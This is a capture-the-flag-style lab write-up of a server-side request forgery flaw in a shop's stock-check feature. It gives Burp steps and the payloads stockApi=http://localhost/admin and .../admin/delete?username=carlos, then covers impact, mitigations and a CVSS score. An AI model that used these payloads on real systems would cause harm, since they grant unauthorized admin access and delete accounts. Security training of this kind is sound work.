# Title: Server-Side Request Forgery (SSRF) Against the Local Server Allowing Admin Access

## Description
The application is vulnerable to Server-Side Request Forgery in the stock-check functionality. To check product stock, the front-end sends a server-side request to an internal stock API, and the full target URL is supplied by the client in the `stockApi` parameter. The server fetches whatever URL it is given without validation, allowing an attacker to point the request at the server's own loopback interface (`http://localhost/`).

By doing so, an attacker can reach the administrative interface — which trusts requests originating from the local machine — and perform privileged actions such as deleting a user.

## Steps to Exploit
1. Browse to a product and click "Check stock".
2. Intercept the resulting `POST /product/stock` request in Burp Suite.
3. Observe the `stockApi` parameter contains a full URL to the internal stock-check service.
4. Replace the `stockApi` URL with `http://localhost/admin`.
5. Forward the request and observe the admin interface returned in the response.
6. Identify the delete URL and set `stockApi` to `http://localhost/admin/delete?username=carlos` to delete the user.

## Proof of Concept

**Original request:**
```
POST /product/stock HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

**Accessing the admin panel via SSRF:**
```
stockApi=http://localhost/admin
```

**Performing the privileged action:**
```
stockApi=http://localhost/admin/delete?username=carlos
```

The server issues the request to its own loopback address, reaching the admin interface that is only meant to be accessible locally, and executes the delete action — confirming SSRF and solving the lab.

![12101](images/12101.png)
![12102](images/12102.png)
![12103](images/12103.png)
![12104](images/12104.png)
![12105](images/12105.png)

## Impact
- Access to internal-only administrative functionality that trusts local requests.
- Ability to delete users, modify data, and fully control the application.
- Bypass of network-level access controls by abusing the server as a proxy.
- Loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Do not accept full URLs from the client; reference back-end services by a server-side identifier or allow-list.
2. Enforce a strict allow-list of permitted hosts/ports/schemes for server-side requests.
3. Block requests to loopback (`127.0.0.0/8`, `localhost`), link-local, and internal address ranges.
4. Require authentication/authorization on the admin interface regardless of request origin.
5. Disable unused URL schemes and follow least-privilege networking (egress filtering).

## CVSS Score
**CVSS v3.1 Score: 9.1 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — Simply substituting the target URL.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact assessed within the application/host context.
- **Confidentiality Impact: High** — Full access to admin data via the local interface.
- **Integrity Impact: High** — Privileged actions such as user deletion.
- **Availability Impact: None** — Not primarily a service-disruption attack.
